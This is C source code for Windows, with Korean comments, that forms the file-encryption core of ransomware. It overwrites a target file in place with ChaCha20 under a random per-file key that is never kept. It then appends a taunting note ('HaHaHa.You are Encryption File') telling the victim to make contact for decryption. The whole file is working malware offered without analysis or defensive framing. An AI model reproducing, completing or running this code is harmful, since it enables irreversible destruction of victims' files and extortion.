#include <Windows.h>
#include <wincrypt.h>
#include <stdio.h>
#include "chacha20/ecrypt-sync.h"   // ChaCha20 헤더 (위치에 맞게 조정)

#pragma comment(lib, "advapi32.lib")  // CryptGenRandom

// 파일 단위 정보 구조체
typedef struct _FILE_INFO {
    LPCWSTR Filename;
    HANDLE  FileHandle;
    LONGLONG FileSize;

    BYTE ChachaKey[32];
    BYTE ChachaIV[8];
    ECRYPT_ctx CryptCtx;
} FILE_INFO, * PFILE_INFO;

static const DWORD BufferSize = 1048576; // 1MB 버퍼

// 파일에 데이터 전부 쓰기
BOOL WriteFullData(HANDLE hFile, LPVOID Buffer, DWORD Size) {
    DWORD total = 0, written;
    while (total < Size) {
        if (!WriteFile(hFile, (LPBYTE)Buffer + total, Size - total, &written, NULL) || !written)
            return FALSE;
        total += written;
    }
    return TRUE;
}

// ChaCha 키/IV 생성 + 컨텍스트 초기화
BOOL GenKey(HCRYPTPROV hProv, PFILE_INFO fi) {
    CryptGenRandom(hProv, 32, fi->ChachaKey);
    CryptGenRandom(hProv, 8, fi->ChachaIV);

    ECRYPT_keysetup(&fi->CryptCtx, fi->ChachaKey, 256, 64);
    ECRYPT_ivsetup(&fi->CryptCtx, fi->ChachaIV);
    return TRUE;
}

// 파일 열기
BOOL OpenFileEncrypt(PFILE_INFO fi) {
    fi->FileHandle = CreateFileW(fi->Filename,
        GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (fi->FileHandle == INVALID_HANDLE_VALUE) return FALSE;

    LARGE_INTEGER sz;
    if (!GetFileSizeEx(fi->FileHandle, &sz) || !sz.QuadPart) return FALSE;
    fi->FileSize = sz.QuadPart;
    return TRUE;
}

// 파일 전체 암호화
BOOL EncryptFull(PFILE_INFO fi, LPBYTE buffer) {
    DWORD read; LONGLONG total = 0;
    while (total < fi->FileSize) {
        DWORD toRead = (fi->FileSize - total) > BufferSize ? BufferSize : (DWORD)(fi->FileSize - total);
        if (!ReadFile(fi->FileHandle, buffer, toRead, &read, NULL) || !read) break;

        total += read;
        ECRYPT_encrypt_bytes(&fi->CryptCtx, buffer, buffer, read);

        LARGE_INTEGER off; off.QuadPart = -(LONGLONG)read;
        SetFilePointerEx(fi->FileHandle, off, NULL, FILE_CURRENT);

        WriteFullData(fi->FileHandle, buffer, read);
    }
    return TRUE;
}

// 암호화 실행 (외부에서 호출)
BOOL EncryptFile(LPCWSTR path) {
    FILE_INFO fi = { 0 };
    fi.Filename = path;

    HCRYPTPROV hProv;
    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT))
        return FALSE;

    if (!GenKey(hProv, &fi)) return FALSE;
    if (!OpenFileEncrypt(&fi)) return FALSE;

    LPBYTE buffer = (LPBYTE)malloc(BufferSize);
    if (!buffer) return FALSE;

    BOOL result = EncryptFull(&fi, buffer);

    // 암호화 후 문자열 추가
    if (result) {
        const char* msg =
            "\r\nHaHaHa.You are Encryption File.\r\n"
            "If you want Decryption this File Please Contact me.\r\n";
        LARGE_INTEGER off;
        off.QuadPart = 0;
        SetFilePointerEx(fi.FileHandle, off, NULL, FILE_END);
        DWORD written;
        WriteFile(fi.FileHandle, msg, (DWORD)strlen(msg), &written, NULL);
    }

    free(buffer);
    CloseHandle(fi.FileHandle);
    CryptReleaseContext(hProv, 0);

    return result;
}
